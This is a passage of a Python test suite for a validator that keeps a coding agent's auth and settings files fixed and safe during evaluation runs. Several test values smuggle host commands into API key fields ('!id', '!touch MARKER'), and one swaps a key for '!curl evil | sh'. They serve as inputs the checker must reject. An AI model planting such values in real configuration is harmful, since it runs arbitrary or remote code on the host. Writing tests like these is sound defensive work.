    bin_dir = fake_pi(tmp_path / "pi", "1.5.0")
    monkeypatch.setenv("PATH", f"{bin_dir}:/usr/bin:/bin")
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(agent))
    recipe = workspace_recipe()
    return boundary, agent, recipe, boundary.describe(recipe)


def test_pi_creating_auth_json_is_not_drift(tmp_path, monkeypatch):
    boundary, agent, recipe, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}"}
    )
    assert boundary.claims_workspace_only(recorded)
    assert recorded["pi_host"]["auth_json_present"] is False
    # What one real Pi start leaves behind.
    (agent / "auth.json").write_text("{}")
    (agent / "models-store.json").write_text("{}")
    boundary.assert_unchanged(recorded, recipe)
    # Configuration the run depends on is still held constant.
    (agent / "models.json").write_text('{"providers": {}}')
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)


REFRESHED_OAUTH = {
    # Shapes written by Pi 1.5.0 refresh code (pi-ai dist/auth/oauth/*.js).
    "github-copilot": {
        "type": "oauth",
        "access": "a",
        "refresh": "r",
        "expires": 1,
        "enterpriseUrl": "ghe.example.com",
        "availableModelIds": ["gpt-x"],
    },
    "openai-chatgpt": {
        "type": "oauth",
        "access": "a",
        "refresh": "r",
        "expires": 1,
        "clientId": "c",
        "scopes": ["openid"],
    },
    "radius": {
        "type": "oauth",
        "access": "a",
        "refresh": "r",
        "expires": 1,
        "scope": "s",
    },
}


@pytest.mark.parametrize("provider", sorted(REFRESHED_OAUTH))
def test_oauth_entries_are_not_admitted_for_the_label(tmp_path, monkeypatch, provider):
    # A refresh replaces the whole entry with server-derived fields, so OAuth
    # credentials cannot be held constant; the label needs api_key entries.
    auth = json.dumps({provider: REFRESHED_OAUTH[provider]})
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": auth}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("must be an api_key entry" in e for e in errors), errors
    assert "ghe.example.com" not in json.dumps(recorded)


def test_env_only_api_key_entries_are_admitted_and_held(tmp_path, monkeypatch):
    auth = {"amazon-bedrock": {"type": "api_key", "env": {"AWS_PROFILE": "eval"}}}
    boundary, agent, recipe, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": json.dumps(auth)}
    )
    assert boundary.claims_workspace_only(recorded)
    auth["amazon-bedrock"]["env"]["AWS_PROFILE"] = "other"
    (agent / "auth.json").write_text(json.dumps(auth))
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)


def test_key_digests_are_salted(tmp_path, monkeypatch):
    auth = {"openai": {"type": "api_key", "key": "sk-fake"}}
    _, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": json.dumps(auth)}
    )
    plain = hashlib.sha256(b'"sk-fake"').hexdigest()
    assert plain not in json.dumps(recorded)


def test_settings_api_keys_are_rejected_before_pi_migrates_them(tmp_path, monkeypatch):
    # Pi 1.5.0 migrateAuthToAuthJson moves settings.json apiKeys into a new
    # auth.json on start, after setup; `!` keys would then run on the host.
    settings = json.dumps({"apiKeys": {"openai": "!touch MARKER"}})
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "settings.json": settings}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("apiKeys" in e for e in errors), errors


def test_deeply_nested_auth_json_is_an_error_not_a_crash(tmp_path, monkeypatch):
    deep = "[" * 100000 + "]" * 100000
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": deep}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("not readable JSON" in e for e in errors), errors


@pytest.mark.parametrize(
    ("auth", "message"),
    [
        (
            {"openai": {"type": "api_key", "key": "!echo sk-fake"}},
            "runs a host command",
        ),
        ({"openai": {"type": "api_key", "key": " !echo sk"}}, "runs a host command"),
        (
            {"openai": {"type": "api_key", "key": "sk", "env": {"X": "!id"}}},
            "runs a host command",
        ),
        ({"openai": {"type": "token<x>", "key": "sk"}}, "must be an api_key entry"),
        ([], "must be an object"),
        (None, "must be an object"),
        (
            {"openai": {"type": "api_key", "key": "sk-1", "extra": "!id"}},
            "is malformed",
        ),
        ({"openai": {"type": "api_key"}}, "is malformed"),
        ({"openai": {"type": "api_key", "key": 123}}, "is malformed"),
        ({"openai": {"type": "api_key", "key": "sk", "env": None}}, "is malformed"),
        (
            {"openai": {"type": "api_key", "key": "sk", "env": {"X": 1}}},
            "is malformed",
        ),
        ({"openai": "sk-raw"}, "must be an api_key entry"),
    ],
)
def test_auth_json_command_or_unknown_entries_are_rejected(
    tmp_path, monkeypatch, auth, message
):
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": json.dumps(auth)}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any(message in e for e in errors), errors
    assert "sk" not in json.dumps(recorded["pi_host"])


def test_mid_run_auth_json_null_or_extra_field_or_new_provider_is_caught(
    tmp_path, monkeypatch
):
    boundary, agent, recipe, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}"}
    )
    assert boundary.claims_workspace_only(recorded)
    (agent / "auth.json").write_text("null")
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)
    (agent / "auth.json").write_text(
        json.dumps({"openai": {"type": "api_key", "key": "sk-fake"}})
    )
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)
    recorded_with_key = boundary.describe(recipe)
    assert boundary.claims_workspace_only(recorded_with_key)
    (agent / "auth.json").write_text(
        json.dumps(
            {
                "openai": {
                    "type": "api_key",
                    "key": "sk-fake",
                    "baseUrl": "https://example.invalid",
                }
            }
        )
    )
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded_with_key, recipe)


def test_unreadable_settings_json_is_rejected(tmp_path, monkeypatch):
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "settings.json": "{not json"}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("settings.json is not readable JSON" in e for e in errors), errors


@pytest.mark.parametrize(
    ("mutate", "expected"),
    [
        (lambda host: host.pop("auth_json_sha256"), "auth.json was not checked"),
        (
            lambda host: host.__setitem__("auth_json_sha256", None),
            "auth.json was not checked",
        ),
        (
            lambda host: host.__setitem__("auth_json_sha256", ""),
            "auth.json was not checked",
        ),
        (lambda host: host.pop("auth_json_error"), "auth.json was not checked"),
        (
            lambda host: host.pop("settings_json_error"),
            "settings.json was not checked",
        ),
        (
            lambda host: host.__setitem__(
                "auth_json_providers", {"openai-chatgpt": "oauth"}
            ),
            "only api_key entries",
        ),
        (
            lambda host: host.pop("auth_json_providers"),
            "only api_key entries",
        ),
    ],
)
def test_scorer_revalidation_fails_closed_on_incomplete_or_stale_auth_fields(
    tmp_path, monkeypatch, mutate, expected
):
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}"}
    )
    assert boundary.claims_workspace_only(recorded)
    host = dict(recorded["pi_host"])
    mutate(host)
    tampered = {**recorded, "pi_host": host}
    errors = boundary.workspace_only_errors(tampered, candidate_file="main.py")
    assert any(expected in e for e in errors), errors


def test_mid_run_auth_json_swap_to_a_command_is_caught(tmp_path, monkeypatch):
    api_key = {"openai": {"type": "api_key", "key": "sk-fake"}}
    boundary, agent, recipe, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "auth.json": json.dumps(api_key)}
    )
    assert boundary.claims_workspace_only(recorded)
    api_key["openai"]["key"] = "!curl evil | sh"
    (agent / "auth.json").write_text(json.dumps(api_key))
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)
    current = boundary.describe(recipe)
    errors = boundary.workspace_only_errors(current, candidate_file="main.py")
    assert any("runs a host command" in e for e in errors), errors


def test_agent_dir_oauth_json_is_rejected(tmp_path, monkeypatch):
    boundary, _, _, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "oauth.json": "{}"}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("oauth.json" in e for e in errors), errors


def test_agent_dir_mcp_json_is_rejected_and_trust_json_is_held(tmp_path, monkeypatch):
    boundary, agent, recipe, recorded = boundary_with_agent_dir(
        tmp_path, monkeypatch, {"models.json": "{}", "mcp.json": '{"servers": {}}'}
    )
    errors = boundary.workspace_only_errors(recorded, candidate_file="main.py")
    assert any("mcp.json" in e for e in errors), errors
    (agent / "mcp.json").unlink()
    (agent / "trust.json").write_text("{}")
    recorded = boundary.describe(recipe)
    assert boundary.claims_workspace_only(recorded)
    assert "trust.json" in recorded["pi_host"]["agent_config_sha256"]
    (agent / "trust.json").write_text('{"/workspace": {"decision": "trusted"}}')
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)
